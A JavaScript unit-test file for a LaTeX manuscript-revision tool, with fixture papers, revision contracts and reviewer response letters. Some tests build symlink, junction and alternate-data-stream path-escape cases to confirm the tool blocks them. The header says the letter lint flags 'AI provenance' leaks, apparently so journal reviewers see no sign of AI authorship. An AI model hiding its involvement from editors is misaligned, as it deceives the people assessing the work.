/**
 * Flow 5 (`v1.4.0` Mode E: `paper-revision`) Strictly Scoped Manuscript Revision,
 * Pure-Blue Marked Comparison PDF & Dual-Color XeLaTeX Response Letter Test Suite.
 *
 * Covers `docs/specs/flow5-paper-revision-arch.md` §2–§5 (Test Value Cards 19–24)
 * and all 16 Cartesian state-matrix cells (`action x reviewMode x HITL x strictSubmission`):
 *   - Card 19: `revision-init` (in-workspace & `--allow-external-input` source dirs, byte-identical
 *     CRLF/LF & UTF-8 BOM cloning, symlink/NTFS-junction/ADS/nested-dir guards, 3-tier response
 *     template resolution & `stySha256` lock, `v1.1` contract validation, bipartite disjoint
 *     same-file shard merging + Wave 2 `paper-reviser-1` spine shard + narrowed `ownership.json`).
 *   - Card 20: `revision-scope-audit` (1-byte source mutation block, pure `report_only` `(0,0,0)`
 *     conservation vs 1-byte block, unauthorized `.tex` & `.cls/.sty` block, out-of-anchor corridor
 *     drift block, EOL/BOM/label/`.bib`-key conservation, and `UNFULFILLED_REVISE_REQ` trace gate).
 *   - Card 21: `marked-manuscript` (`prepare` + `verify`, pure blue `RGB(0,0,255)` + nested bold
 *     orange `RGB(230,97,0)` `\ifAPSInAuthorCheck` priority lock with `[#1]` zero double-`TBD:`
 *     prefix, `deletedSpans[]`, `MH-1..MH-8` LaTeX crash guards, 100% stripped token identity vs
 *     1-word divergence block, clean markup leak block, and page-count drift detection).
 *   - Card 22: `response-letter-lint` (`RL-1..RL-12`: controlled `\authorcheck` vs `--strict-submission`,
 *     bare `TODO` / missing `\Set*` / missing `manuscriptchange[loc]`, EN/ZH AI provenance & path
 *     leaks, `we will` vs `--allow-future-commitments`, blame/score/brushoff/thanks-only blocks,
 *     per-comment pairing FSM, verbatim `revisedexcerpt` sync, page bounds, missing/dummy image
 *     blocks, `REQ` coverage, and 60KB `<100ms` linear $O(N)$ anti-ReDoS benchmark).
 *   - Card 23: `manuscript-lint --diff-only-against` (`baselineInheritedAdvisories[]` vs new-edit
 *     blocking + expanded Reviewer/Editor/Advisor patch phrases), `stage-deliverable --mode paper-revision`
 *     (`normal` / `review` / `--report-only`, `.xdv` stripping, `.cls/.sty` & `response-template.sty`
 *     SHA-256 tamper block, symlink escape block, dual-surface `\authorcheck` index), and `scaffold`
 *     `response-template.sty` SHA-256 identity + `validatePlugin` 0-error / 0-warning verification.
 *   - Card 24: `lib-swarm-scope.mjs` Mode E TCB read-only guards (`baseline/**`, `revision-contract.json`,
 *     dynamic `<source_paper_dir>/**`), `deai-checker` blind isolation, `stop-gate.mjs` Mode E
 *     contracts, and the full 4x4=16 Mode E state-matrix verification.
 */
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import * as crypto from 'node:crypto';
import * as fs from 'node:fs';
import * as path from 'node:path';
import { describe, test } from 'node:test';
import * as zlib from 'node:zlib';

import {
  DEFAULT_OWNERSHIP,
  checkSwarmOwnership,
} from '../plugin/hooks/lib-swarm-scope.mjs';
import {
  LATEX_BUILD_GARBAGE_RE,
  PaperToolsError,
  REVISION_PATCH_PHRASES,
  SUBCOMMANDS,
  initWorkspace,
  logAudit,
  manuscriptLint,
  markedManuscript,
  responseLetterLint,
  revisionInit,
  revisionScopeAudit,
  stageDeliverable,
} from '../plugin/hooks/paper-tools-cli.mjs';
import { evaluateStopContract } from '../plugin/hooks/stop-gate.mjs';
import { TEXT_EXT_RE, isTextTemplateFile, scaffoldSwarm } from '../scripts/scaffold.mjs';
import { validatePlugin } from '../scripts/validate-plugin.mjs';
import {
  PLUGIN_DIR,
  REPO_ROOT,
  SLUG,
  makeTmpDir,
  rmrf,
  runPaperCli,
  step,
  stopPayload,
  withStateRoot,
  workerSteps,
  writeRel,
  writeTranscript,
} from './helpers/swarm-fixtures.mjs';

const DIR_LINK_TYPE = process.platform === 'win32' ? 'junction' : 'dir';

function withTmp(prefix, fn) {
  const dir = makeTmpDir(prefix);
  try {
    return fn(dir);
  } finally {
    rmrf(dir);
  }
}

function sha256File(absPath) {
  return crypto.createHash('sha256').update(fs.readFileSync(absPath)).digest('hex');
}

function crc32(buf) {
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i++) {
    c ^= buf[i];
    for (let k = 0; k < 8; k++) c = (c >>> 1) ^ (0xedb88320 & -(c & 1));
  }
  return (c ^ 0xffffffff) >>> 0;
}

function pngChunk(type, data) {
  const len = Buffer.alloc(4);
  len.writeUInt32BE(data.length, 0);
  const typeBuf = Buffer.from(type, 'ascii');
  const crc = Buffer.alloc(4);
  crc.writeUInt32BE(crc32(Buffer.concat([typeBuf, data])), 0);
  return Buffer.concat([len, typeBuf, data, crc]);
}

function makePngBuffer(width = 1200, height = 800) {
  const sig = Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]);
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(width, 0);
  ihdr.writeUInt32BE(height, 4);
  ihdr[8] = 8; // bit depth
  ihdr[9] = 2; // RGB
  const rawScanline = Buffer.from([0, 0, 0, 255]); // filter 0 + 1 blue pixel
  const idat = zlib.deflateSync(rawScanline);
  return Buffer.concat([sig, pngChunk('IHDR', ihdr), pngChunk('IDAT', idat), pngChunk('IEND', Buffer.alloc(0))]);
}

/** Populates a multi-file IEEE LaTeX manuscript fixture with CRLF, LF+BOM, labels, tables, and .bib. */
function createSourcePaperFixture(baseDir, relDir = 'inputs/my-paper') {
  const paperRoot = path.join(baseDir, ...relDir.split('/'));
  fs.mkdirSync(path.join(paperRoot, 'sections'), { recursive: true });
  fs.mkdirSync(path.join(paperRoot, 'figures'), { recursive: true });

  // IEEEtran.cls read-only stub
  fs.writeFileSync(path.join(paperRoot, 'IEEEtran.cls'), '% Official IEEEtran class stub (read-only)\n\\NeedsTeXFormat{LaTeX2e}\n', 'utf8');

  // main.tex with LF
  fs.writeFileSync(
    path.join(paperRoot, 'main.tex'),
    [
      '\\documentclass[journal]{IEEEtran}',
      '\\usepackage[table]{xcolor}',
      '\\usepackage{amsmath,booktabs,graphicx,hyperref}',
      '\\begin{document}',
      '\\title{Degree-Calibrated Message Passing for Sparse Graphs}',
      '\\author{Jane Doe and John Smith}',
      '\\maketitle',
      '\\begin{abstract}',
      'We study degree-calibrated message passing on sparse graphs and achieve 91.4\\% accuracy on Cora.',
      '\\end{abstract}',
      '\\input{sections/intro}',
      '\\input{sections/method}',
      '\\input{sections/experiments}',
      '\\input{sections/ablation}',
      '\\input{sections/conclusion}',
      '\\bibliographystyle{IEEEtran}',
      '\\bibliography{refs}',
      '\\end{document}',
      '',
    ].join('\n'),
    'utf8'
  );

  // sections/intro.tex with UTF-8 BOM + LF
  const introBody = [
    '\\section{Introduction}\\label{sec:intro}',
    'Graph neural networks rely on neighborhood aggregation~\\cite{kipf2017semi}.',
    'Our main contribution is a degree-calibrated normalization scheme with 91.4\\% accuracy.',
    '',
  ].join('\n');
  fs.writeFileSync(path.join(paperRoot, 'sections', 'intro.tex'), Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from(introBody, 'utf8')]));

  // sections/method.tex with CRLF (\r\n) to test byte-identical CRLF preservation!
  const methodBody = [
    '\\section{Methodology}\\label{sec:method}',
    'Let $G = (V, E)$ denote an attributed graph with adjacency matrix $A$.',
    'Specifically, the normalized aggregation weight is defined as',
    '\\begin{equation}\\label{eq:deg}',
    '\\alpha_{ij} = \\frac{1}{\\sqrt{d_i d_j}}',
    '\\end{equation}',
    'where $d_i$ denotes the in-degree of node $v_i$.',
    'For multi-hop propagation, we stack $L = 3$ message-passing layers with residual gating.',
    '',
  ].join('\r\n');
  fs.writeFileSync(path.join(paperRoot, 'sections', 'method.tex'), Buffer.from(methodBody, 'utf8'));

  // sections/experiments.tex with legacy untouched dash/slop in paragraph 1 and editable anchor in paragraph 2
  fs.writeFileSync(
    path.join(paperRoot, 'sections', 'experiments.tex'),
    [
      '\\section{Experiments}\\label{sec:exp}',
      'Legacy untouched note --- this baseline plays a pivotal role in standard benchmarks.',
      '',
      'All baselines are evaluated over 5 fixed random seeds (42--46) on Cora and CiteSeer.',
      '\\begin{table}[t]',
      '\\caption{Node classification accuracy (\\%) on Cora.}\\label{tab:cora}',
      '\\centering',
      '\\begin{tabular}{lcc}',
      '\\toprule',
      'Method & Cora & CiteSeer \\\\',
      '\\midrule',
      'GCN~\\cite{kipf2017semi} & 81.5 & 70.3 \\\\',
      'DCMP (Ours) & 91.4 & 79.8 \\\\',
      '\\bottomrule',
      '\\end{tabular}',
      '\\end{table}',
      '',
    ].join('\n'),
    'utf8'
  );

  // sections/ablation.tex
  fs.writeFileSync(
    path.join(paperRoot, 'sections', 'ablation.tex'),
    [
      '\\section{Ablation Study}\\label{sec:ablation}',
      'Removing residual gating reduces accuracy from 91.4\\% to 89.7\\% on Cora.',
      'We further evaluate sensitivity to layer depth $L \\in \\{1, 2, 3, 4\\}$.',
      '',
    ].join('\n'),
    'utf8'
  );

  // sections/conclusion.tex
  fs.writeFileSync(
    path.join(paperRoot, 'sections', 'conclusion.tex'),
    [
      '\\section{Conclusion}\\label{sec:conclusion}',
      'We presented DCMP for sparse graph learning and demonstrated consistent gains.',
      '',
    ].join('\n'),
    'utf8'
  );

  // refs.bib
  fs.writeFileSync(
    path.join(paperRoot, 'refs.bib'),
    [
      '@inproceedings{kipf2017semi,',
      '  author = {Kipf, Thomas N. and Welling, Max},',
      '  title = {Semi-Supervised Classification with Graph Convolutional Networks},',
      '  booktitle = {ICLR},',
      '  year = {2017}',
      '}',
      '@inproceedings{velickovic2018gat,',
      '  author = {Velickovic, Petar and Cucurull, Guillem and Casanova, Arantxa and Romero, Adriana and Lio, Pietro and Bengio, Yoshua},',
      '  title = {Graph Attention Networks},',
      '  booktitle = {ICLR},',
      '  year = {2018}',
      '}',
      '',
    ].join('\n'),
    'utf8'
  );

  fs.writeFileSync(path.join(paperRoot, 'figures', 'arch.png'), makePngBuffer(1200, 800));

  // Build garbage & legacy hidden folder that MUST stay in source-tree-sha256.json but NEVER leak into working-copy/
  fs.writeFileSync(path.join(paperRoot, 'main.aux'), '\\relax\n', 'utf8');
  fs.writeFileSync(path.join(paperRoot, 'main.xdv'), 'XDV_BINARY_STUB', 'utf8');
  fs.mkdirSync(path.join(paperRoot, '.flowcopilot-revision'), { recursive: true });
  fs.writeFileSync(path.join(paperRoot, '.flowcopilot-revision', 'old-state.json'), '{"legacy":true}\n', 'utf8');

  return paperRoot;
}

/** Builds a valid v1.1 revision contract matching createSourcePaperFixture(). */
function makeValidContract(overrides = {}) {
  const requestedChanges = overrides.requestedChanges || [
    {
      changeId: 'REQ-01',
      reviewerId: 'Reviewer 1',
      commentIndex: 1,
      underlyingDoubt: 'technical_validity',
      requestVerbatim: 'Clarify the normalization denominator in Eq. (1) when node degree is zero.',
      action: 'revise',
      operation: 'replace',
      inspectionTargets: ['sections/method.tex'],
      allowedFiles: ['sections/method.tex'],
      allowedLocations: [
        {
          file: 'sections/method.tex',
          section: '2 Methodology',
          anchorBefore: 'Specifically, the normalized aggregation weight is defined as\n\\begin{equation}\\label{eq:deg}\n',
          baselineExcerpt: '\\alpha_{ij} = \\frac{1}{\\sqrt{d_i d_j}}',
          anchorAfter: '\n\\end{equation}\nwhere $d_i$ denotes the in-degree of node $v_i$.',
        },
      ],
      allowedAuxiliaryFiles: [],
      allowBibChange: false,
      allowFigureChange: false,
      allowLinkedSectionChange: false,
      standardRefs: ['paper-rigor Logic 5'],
      evidenceNeeds: ['Zero-degree clamping check'],
      verificationItems: ['Anchor-bounded diff'],
      acceptance: 'Denominator explicitly clamps degree with max(d, 1).',
    },
    {
      changeId: 'REQ-02',
      reviewerId: 'Reviewer 2',
      commentIndex: 1,
      underlyingDoubt: 'fairness',
      requestVerbatim: 'Confirm whether all baselines use the exact same 5 random seeds without modifying the text if already stated.',
      action: 'report_only',
      operation: 'none',
      inspectionTargets: ['sections/experiments.tex'],
      allowedFiles: [],
      allowedLocations: [],
      allowedAuxiliaryFiles: [],
      allowBibChange: false,
      allowFigureChange: false,
      allowLinkedSectionChange: false,
      standardRefs: ['paper-rigor Logic 9'],
      evidenceNeeds: ['Verify seeds 42--46'],
      verificationItems: ['Zero-byte diff on sections/experiments.tex'],
      acceptance: 'Confirmed in response letter with \\NoChangeNeeded.',
    },
  ];
  return {
    contractVersion: '1.1',
    reviewMode: 'review',
    reviewModeReason: 'Peer-review comments from 2 reviewers',
    scopeMode: 'strict_explicit_only',
    venueSource: 'inherited',
    effectiveVenue: 'IEEE Transactions',
    venueSelectionReason: 'Inherited from IEEEtran.cls',
    generateCleanPdf: true,
    generateMarkedPdf: true,
    requestedChangeCount: requestedChanges.length,
    allowedNewFiles: [],
    ...overrides,
    requestedChanges,
    observedButNotApplied: overrides.observedButNotApplied || [],
  };
}

/** Populates a valid complete LaTeX response-letter directory that passes RL-1..RL-12. */
function populateValidResponseLetter(cwd, { includeAuthorCheck = false, excerptText = null } = {}) {
  const rlRoot = path.join(cwd, 'work', '09-revisions', 'response-letter');
  fs.mkdirSync(path.join(rlRoot, 'responses'), { recursive: true });
  fs.mkdirSync(path.join(rlRoot, 'assets'), { recursive: true });

  const builtinTpl = path.join(PLUGIN_DIR, 'assets', 'templates', 'response-letter');
  if (fs.existsSync(path.join(builtinTpl, 'response-template.sty'))) {
    fs.copyFileSync(path.join(builtinTpl, 'response-template.sty'), path.join(rlRoot, 'response-template.sty'));
  } else {
    fs.writeFileSync(path.join(rlRoot, 'response-template.sty'), '% stub sty\n', 'utf8');
  }

  fs.writeFileSync(path.join(rlRoot, 'assets', 'eq1-crop.png'), makePngBuffer(1200, 600));

  const msIdVal = includeAuthorCheck ? '\\authorcheck{TBD: Fill journal Manuscript ID}' : 'TPAMI-2026-08192';
  fs.writeFileSync(
    path.join(rlRoot, 'metadata.tex'),
    [
      '\\SetJournal{IEEE Transactions on Pattern Analysis and Machine Intelligence}',
      `\\SetManuscriptID{${msIdVal}}`,
      '\\SetArticleType{Regular Paper}',
      '\\SetPaperTitle{Degree-Calibrated Message Passing for Sparse Graphs}',
      '\\SetResponseDate{\\today}',
      '\\SetRevisionRound{First Revision}',
      '\\SetAuthorName{Jane Doe and John Smith}',
      '',
    ].join('\n'),
    'utf8'
  );

  fs.writeFileSync(
    path.join(rlRoot, 'main.tex'),
    [
      '\\documentclass[11pt,a4paper]{article}',
      '\\usepackage{response-template}',
      '\\input{metadata}',
      '\\begin{document}',
      '\\MakeResponseTitle',
      '\\input{responses/cover-letter}',
      '\\ResponseContents',
      '\\input{responses/editor}',
      '\\input{responses/reviewer-1}',
      '\\input{responses/reviewer-2}',
      '\\input{responses/closing}',
      '\\end{document}',
      '',
    ].join('\n'),
    'utf8'
  );

  fs.writeFileSync(
    path.join(rlRoot, 'responses', 'cover-letter.tex'),
    [
      '\\begin{covernote}',
      'We sincerely thank the Associate Editor and the anonymous reviewers for their constructive assessment.',
      'We have revised the manuscript to clarify zero-degree normalization and verified all multi-seed protocols.',
      'Reviewer comments appear in black, confirmed revisions appear in pure blue, and any author-pending item uses bold orange.',
      '\\end{covernote}',
      '',
    ].join('\n'),
    'utf8'
  );

  fs.writeFileSync(
    path.join(rlRoot, 'responses', 'editor.tex'),
    [
      '\\EditorSection',
      'We appreciate the Associate Editor coordinating the review process and have addressed every point below.',
      '',
    ].join('\n'),
    'utf8'
  );

  const excerpt =
    excerptText ||
    'Specifically, the normalized aggregation weight is defined as \\alpha_{ij} = \\frac{1}{\\sqrt{\\max(d_i, 1)\\max(d_j, 1)}} where $d_i$ denotes the in-degree of node $v_i$.';

  fs.writeFileSync(
    path.join(rlRoot, 'responses', 'reviewer-1.tex'),
    [
      '\\ReviewerSection{1}',
      '% REQ-ID: REQ-01',
      '\\begin{reviewcomment}[Comment 1.1]',
      'Clarify the normalization denominator in Eq. (1) when node degree is zero. (Note: Reviewer wrote TODO check zero-degree case.)',
      '\\end{reviewcomment}',
      '\\begin{response}',
      'We thank Reviewer 1 for highlighting the zero-degree boundary condition in sparse graphs.',
      'Because isolated nodes satisfy $d_i = 0$ in directed citation graphs, our implementation clamps each degree denominator via $\\max(d_i, 1)$ before taking the square root, preventing division by zero while preserving unit self-loop scaling.',
      'We have updated Equation (1) in Section 2 (Page 3) to state this clamping operator explicitly.',
      '\\end{response}',
      '\\begin{manuscriptchange}[Section 2 Methodology, Equation (1), Page 3]',
      '\\begin{revisedexcerpt}',
      excerpt,
      '\\end{revisedexcerpt}',
      '\\ChangeScreenshot{assets/eq1-crop.png}{Updated zero-degree clamped denominator in Equation (1).}',
      '\\end{manuscriptchange}',
      '',
    ].join('\n'),
    'utf8'
  );

  fs.writeFileSync(
    path.join(rlRoot, 'responses', 'reviewer-2.tex'),
    [
      '\\ReviewerSection{2}',
      '% REQ-ID: REQ-02',
      '\\begin{reviewcomment}[Comment 2.1]',
      'Confirm whether all baselines use the exact same 5 random seeds without modifying the text if already stated.',
      '\\end{reviewcomment}',
      '\\begin{response}',
      'We confirm that every baseline and our proposed DCMP model in Table 1 were evaluated across the exact same five random seeds (42, 43, 44, 45, and 46) under identical train/validation/test splits.',
      'Since Section 3 (Page 5) already states ``All baselines are evaluated over 5 fixed random seeds (42--46) on Cora and CiteSeer,\'\' no manuscript edit was necessary.',
      '\\end{response}',
      '\\NoChangeNeeded{Verified in Section 3 Experiments (Page 5): all baselines share fixed random seeds 42--46.}',
      '',
    ].join('\n'),
    'utf8'
  );

  fs.writeFileSync(
    path.join(rlRoot, 'responses', 'closing.tex'),
    '\\ClosingBlock{We thank the Editor and Reviewers again for their insightful feedback.}\n',
    'utf8'
  );

  return rlRoot;
}

// ============================================================================
// Suite 1 — Card 19: `revision-init`
// ============================================================================

describe('Card 19: revision-init byte-identical cloning, 3-tier template staging, contract validation & disjoint shards', () => {
  test('clones in-workspace and --allow-external-input source dirs byte-for-byte (preserving CRLF & UTF-8 BOM, stripping .xdv/.aux)', () =>
    withTmp('f5-init-clone-', (outer) => {
      const cwd = path.join(outer, 'workspace');
      const extPaper = createSourcePaperFixture(outer, 'external-paper');
      fs.mkdirSync(cwd, { recursive: true });

      // External source without --allow-external-input MUST throw exitCode 2
      assert.throws(
        () => revisionInit({ cwd, sourcePaperDir: extPaper, allowExternalInput: false }),
        (err) => err instanceof PaperToolsError && err.exitCode === 2
      );

      // External source WITH --allow-external-input succeeds
      const res1 = revisionInit({ cwd, sourcePaperDir: extPaper, allowExternalInput: true, mode: 'review' });
      assert.equal(res1.ok, true, JSON.stringify(res1.errors));
      assert.equal(res1.mainTex, 'main.tex');
      assert.equal(res1.inheritedVenue.cls, 'IEEEtran');
      assert.equal(res1.responseTemplate.source, 'builtin');
      assert.match(res1.responseTemplate.stySha256, /^[0-9a-f]{64}$/);

      // Exact byte preservation: CRLF on sections/method.tex & UTF-8 BOM on sections/intro.tex
      const srcMethodBytes = fs.readFileSync(path.join(extPaper, 'sections', 'method.tex'));
      const wcMethodBytes = fs.readFileSync(path.join(cwd, 'work', '09-revisions', 'working-copy', 'sections', 'method.tex'));
      const snapMethodBytes = fs.readFileSync(path.join(cwd, 'work', '09-revisions', 'baseline', 'snapshot', 'sections', 'method.tex'));
      assert.equal(Buffer.compare(srcMethodBytes, wcMethodBytes), 0, 'CRLF bytes must be 100% identical in working-copy');
      assert.equal(Buffer.compare(srcMethodBytes, snapMethodBytes), 0, 'CRLF bytes must be 100% identical in baseline/snapshot');
      assert.ok(wcMethodBytes.includes(Buffer.from('\r\n')), 'CRLF line endings preserved');

      const srcIntroBytes = fs.readFileSync(path.join(extPaper, 'sections', 'intro.tex'));
      const wcIntroBytes = fs.readFileSync(path.join(cwd, 'work', '09-revisions', 'working-copy', 'sections', 'intro.tex'));
      assert.equal(Buffer.compare(srcIntroBytes, wcIntroBytes), 0, 'UTF-8 BOM bytes must be 100% identical');
      assert.equal(wcIntroBytes[0], 0xef);
      assert.equal(wcIntroBytes[1], 0xbb);
      assert.equal(wcIntroBytes[2], 0xbf);

      // Build garbage (.aux, .xdv) and legacy .flowcopilot-revision stripped from working-copy, while recorded in source-tree-sha256.json
      assert.equal(fs.existsSync(path.join(cwd, 'work', '09-revisions', 'working-copy', 'main.aux')), false);
      assert.equal(fs.existsSync(path.join(cwd, 'work', '09-revisions', 'working-copy', 'main.xdv')), false);
      assert.equal(fs.existsSync(path.join(cwd, 'work', '09-revisions', 'working-copy', '.flowcopilot-revision')), false);
      const srcTree = fs.readFileSync(path.join(cwd, 'work', '09-revisions', 'baseline', 'source-tree-sha256.json'), 'utf8');
      assert.ok(srcTree.includes('main.xdv'), 'source-tree-sha256.json records full original tree for bijection audit');

      // Idempotent Pass 2 preserves working-copy edits and lockedRevisionFolderName unless source was mutated
      const wcMethodPath = path.join(cwd, 'work', '09-revisions', 'working-copy', 'sections', 'method.tex');
      const editedMethod = wcMethodBytes.toString('utf8').replace('\\sqrt{d_i d_j}', '\\sqrt{\\max(d_i,1)\\max(d_j,1)}');
      fs.writeFileSync(wcMethodPath, editedMethod, 'utf8');

      const res2 = revisionInit({ cwd, sourcePaperDir: extPaper, allowExternalInput: true, mode: 'review' });
      assert.equal(res2.ok, true);
      assert.equal(res2.lockedRevisionFolderName, res1.lockedRevisionFolderName);
      assert.ok(fs.readFileSync(wcMethodPath, 'utf8').includes('\\max(d_i,1)'), 'Pass 2 must not clobber working-copy progress');

      // Mutating external source by 1 byte causes subsequent revisionInit to fail with SOURCE_PAPER_MODIFIED
      fs.appendFileSync(path.join(extPaper, 'sections', 'conclusion.tex'), '% mutated\n');
      const res3 = revisionInit({ cwd, sourcePaperDir: extPaper, allowExternalInput: true, mode: 'review' });
      assert.equal(res3.ok, false);
      assert.match(JSON.stringify(res3.errors), /SOURCE_PAPER_MODIFIED/);
    }));

  test('blocks nested source/working-copy overlap, symlinks/junctions, and NTFS ADS streams with exitCode 2', () =>
    withTmp('f5-init-guards-', (outer) => {
      const cwd = path.join(outer, 'workspace');
      createSourcePaperFixture(cwd, 'inputs/my-paper');

      // 1. Nested overlap: workingCopy inside sourcePaperDir
      assert.throws(
        () => revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', workingCopyDir: 'inputs/my-paper/sub-copy' }),
        (err) => err instanceof PaperToolsError && err.exitCode === 2
      );

      // 2. NTFS Alternate Data Stream path
      assert.throws(
        () => revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper:hidden' }),
        (err) => err instanceof PaperToolsError && err.exitCode === 2
      );

      // 3. Symlink/junction inside sourcePaperDir escaping workspace
      const outsideSecret = path.join(outer, 'outside-secret');
      fs.mkdirSync(outsideSecret, { recursive: true });
      fs.writeFileSync(path.join(outsideSecret, 'leak.tex'), 'SECRET\n', 'utf8');
      fs.symlinkSync(outsideSecret, path.join(cwd, 'inputs', 'my-paper', 'linked-escape'), DIR_LINK_TYPE);
      assert.throws(
        () => revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper' }),
        (err) => err instanceof PaperToolsError && err.exitCode === 2
      );
    }));

  test('resolves 3-tier response-letter templates (P1 explicit > P2 inputs/response-template > P3 builtin) and normal mode none', () =>
    withTmp('f5-init-tpl3-', (outer) => {
      // Normal mode without --response-template -> source: 'none'
      const cwdNormal = path.join(outer, 'ws-normal');
      createSourcePaperFixture(cwdNormal, 'inputs/my-paper');
      const rNorm = revisionInit({ cwd: cwdNormal, sourcePaperDir: 'inputs/my-paper', mode: 'normal' });
      assert.equal(rNorm.ok, true);
      assert.equal(rNorm.responseTemplate.source, 'none');
      assert.equal(rNorm.responseTemplate.stySha256, null);

      // P2 workspace inputs/response-template overrides P3 builtin
      const cwdP2 = path.join(outer, 'ws-p2');
      createSourcePaperFixture(cwdP2, 'inputs/my-paper');
      writeRel(cwdP2, 'inputs/response-template/response-template.sty', '% Custom P2 response-template\n\\ProvidesPackage{response-template}\n');
      writeRel(cwdP2, 'inputs/response-template/main.tex', '\\documentclass{article}\\usepackage{response-template}\\begin{document}P2\\end{document}\n');
      const p2Sha = sha256File(path.join(cwdP2, 'inputs', 'response-template', 'response-template.sty'));
      const rP2 = revisionInit({ cwd: cwdP2, sourcePaperDir: 'inputs/my-paper', mode: 'review' });
      assert.equal(rP2.ok, true);
      assert.equal(rP2.responseTemplate.source, 'workspace-inputs');
      assert.equal(rP2.responseTemplate.stySha256, p2Sha);

      // P1 --response-template overrides P2 workspace-inputs
      writeRel(cwdP2, 'inputs/explicit-tpl/main.tex', '\\documentclass{article}\\begin{document}Custom heterogeneous template\\end{document}\n');
      writeRel(cwdP2, 'work/empty-rl-copy', ''); // dummy file won't interfere
      const cwdP1 = path.join(outer, 'ws-p1');
      createSourcePaperFixture(cwdP1, 'inputs/my-paper');
      writeRel(cwdP1, 'inputs/response-template/response-template.sty', '% P2 ignored\n');
      writeRel(cwdP1, 'inputs/response-template/main.tex', '\\documentclass{article}\\begin{document}P2\\end{document}\n');
      writeRel(cwdP1, 'inputs/custom-p1/main.tex', '\\documentclass{article}\\begin{document}P1 custom-tex\\end{document}\n');
      const rP1 = revisionInit({
        cwd: cwdP1,
        sourcePaperDir: 'inputs/my-paper',
        mode: 'review',
        responseTemplatePath: 'inputs/custom-p1',
      });
      assert.equal(rP1.ok, true);
      assert.equal(rP1.responseTemplate.source, 'explicit');
      assert.equal(rP1.responseTemplate.mode, 'custom-tex');
    }));

  test('validates v1.1 contracts: blocks REQ count mismatch, report_only 6-zero violation, template edit, and missing/duplicate anchors', () =>
    withTmp('f5-init-contract-neg-', (cwd) => {
      createSourcePaperFixture(cwd, 'inputs/my-paper');
      // Add a duplicate sentence in ablation.tex to test ANCHOR_NOT_UNIQUE
      writeRel(
        cwd,
        'inputs/my-paper/sections/ablation.tex',
        [
          '\\section{Ablation Study}\\label{sec:ablation}',
          'Repeated anchor sentence for sensitivity check.',
          'Middle paragraph.',
          'Repeated anchor sentence for sensitivity check.',
          '',
        ].join('\n')
      );

      // 1. REQ_COUNT_MISMATCH
      const badCountPath = writeRel(cwd, 'work/c-count.json', { ...makeValidContract(), requestedChangeCount: 99 });
      const rCount = revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath: badCountPath });
      assert.equal(rCount.ok, false);
      assert.equal(rCount.contractValidated, false);
      assert.match(JSON.stringify(rCount.errors), /REQ_COUNT_MISMATCH/);

      // 2. INVALID_REVIEW_MODE (legacy advisor_direct rejected)
      const badModePath = writeRel(cwd, 'work/c-mode.json', makeValidContract({ reviewMode: 'advisor_direct' }));
      const rMode = revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath: badModePath });
      assert.equal(rMode.ok, false);
      assert.match(JSON.stringify(rMode.errors), /INVALID_REVIEW_MODE/);

      // 3. REPORT_ONLY_SIX_ZERO_VIOLATION
      const badSixZero = makeValidContract();
      badSixZero.requestedChanges[1] = { ...badSixZero.requestedChanges[1], allowedFiles: ['sections/experiments.tex'] };
      const badSixPath = writeRel(cwd, 'work/c-six.json', badSixZero);
      const rSix = revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath: badSixPath });
      assert.equal(rSix.ok, false);
      assert.match(JSON.stringify(rSix.errors), /REPORT_ONLY_SIX_ZERO_VIOLATION/);

      // 4. FORBIDDEN_TEMPLATE_EDIT (.cls/.sty in allowedFiles)
      const badTpl = makeValidContract();
      badTpl.requestedChanges[0] = {
        ...badTpl.requestedChanges[0],
        allowedFiles: ['IEEEtran.cls'],
        allowedLocations: [{ file: 'IEEEtran.cls', section: 'cls', anchorBefore: '% Official', baselineExcerpt: ' IEEEtran', anchorAfter: ' class' }],
      };
      const rTpl = revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath: writeRel(cwd, 'work/c-tpl.json', badTpl) });
      assert.equal(rTpl.ok, false);
      assert.match(JSON.stringify(rTpl.errors), /FORBIDDEN_TEMPLATE_EDIT/);

      // 5. ANCHOR_NOT_FOUND
      const badMissingAnchor = makeValidContract();
      badMissingAnchor.requestedChanges[0] = {
        ...badMissingAnchor.requestedChanges[0],
        allowedLocations: [
          {
            file: 'sections/method.tex',
            section: '2',
            anchorBefore: 'Nonexistent anchor before text',
            baselineExcerpt: 'missing formula',
            anchorAfter: 'nonexistent after',
          },
        ],
      };
      const rMiss = revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath: writeRel(cwd, 'work/c-miss.json', badMissingAnchor) });
      assert.equal(rMiss.ok, false);
      assert.match(JSON.stringify(rMiss.errors), /ANCHOR_NOT_FOUND/);

      // 6. ANCHOR_NOT_UNIQUE
      const badDupAnchor = makeValidContract({
        requestedChanges: [
          {
            ...makeValidContract().requestedChanges[0],
            allowedFiles: ['sections/ablation.tex'],
            allowedLocations: [
              {
                file: 'sections/ablation.tex',
                section: '4',
                anchorBefore: 'Repeated anchor ',
                baselineExcerpt: 'sentence',
                anchorAfter: ' for sensitivity check.',
              },
            ],
          },
        ],
      });
      const rDup = revisionInit({ cwd, sourcePaperDir: 'inputs/my-paper', contractPath: writeRel(cwd, 'work/c-dup.json', badDupAnchor) });
      assert.equal(rDup.ok, false);
      assert.match(JSON.stringify(rDup.errors), /ANCHOR_NOT_UNIQUE/);
    }));

  test('computes bipartite same-file merged shards + Wave 2 spineShard and narrows ownership.json (including allReportOnly full lock)', () =>
    withTmp('f5-init-shards-', (outer) => {
      const cwd = path.join(outer, 'ws');
      const stateDir = path.join(outer, 'state');
      createSourcePaperFixture(cwd, 'inputs/my-paper');

      const multiContract = makeValidContract({
        requestedChanges: [
          // REQ-01 touches method.tex
          makeValidContract().requestedChanges[0],
          // REQ-02 touches method.tex AND ablation.tex -> must merge with REQ-01 into paper-reviser-2!
          {
            changeId: 'REQ-02',
            reviewerId: 'Reviewer 1',
            commentIndex: 2,
            underlyingDoubt: 'completeness',
            requestVerbatim: 'Cross-reference depth L=3 between Methodology and Ablation.',
            action: 'revise',
